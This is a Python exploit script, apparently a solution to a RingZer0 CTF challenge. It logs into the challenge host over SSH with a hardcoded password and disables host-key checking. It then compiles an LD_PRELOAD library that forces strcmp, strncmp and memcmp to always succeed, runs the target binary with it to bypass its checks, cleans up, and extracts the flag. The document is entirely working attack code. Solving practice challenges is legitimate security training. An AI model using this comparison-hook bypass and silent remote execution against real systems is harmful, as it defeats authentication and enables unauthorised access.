#!/usr/bin/env python3
import os
import re
import secrets
import subprocess
import sys

HOST = "challenges.ringzer0ctf.com"
PORT = "10162"
USER = "pwnme"
PASS = "6Kohr84Vsa"

REMOTE = r'''
set -e
nonce="$1"
cat > /tmp/rz_hook.c <<'C'
#define _GNU_SOURCE
#include <string.h>
int strcmp(const char *a, const char *b) { return 0; }
int strncmp(const char *a, const char *b, size_t n) { return 0; }
int memcmp(const void *a, const void *b, size_t n) { return 0; }
C
cd /tmp
/usr/bin/gcc -shared -fPIC -o /tmp/rz_hook.so /tmp/rz_hook.c
cd /home/pwnme
echo "NONCE:$nonce"
printf 'x\ny\n' | LD_PRELOAD=/tmp/rz_hook.so ./pwn
rm -f /tmp/rz_hook.c /tmp/rz_hook.so
'''

def main():
    nonce = secrets.token_hex(8)
    cmd = [
        "sshpass", "-p", PASS, "ssh",
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "LogLevel=ERROR",
        "-p", PORT, f"{USER}@{HOST}",
        "bash", "-s", "--", nonce,
    ]
    proc = subprocess.run(cmd, input=REMOTE, text=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=30)
    print(proc.stdout, end="")
    m = re.search(r"FLAG-[A-Za-z0-9]+", proc.stdout)
    if f"NONCE:{nonce}" not in proc.stdout or not m:
        print(f"VERIFY_FAILED nonce={nonce} rc={proc.returncode}", file=sys.stderr)
        return 1
    print(f"VERIFIED_NONCE:{nonce}")
    print(f"FLAG:{m.group(0)}")
    return 0

if __name__ == "__main__":
    raise SystemExit(main())
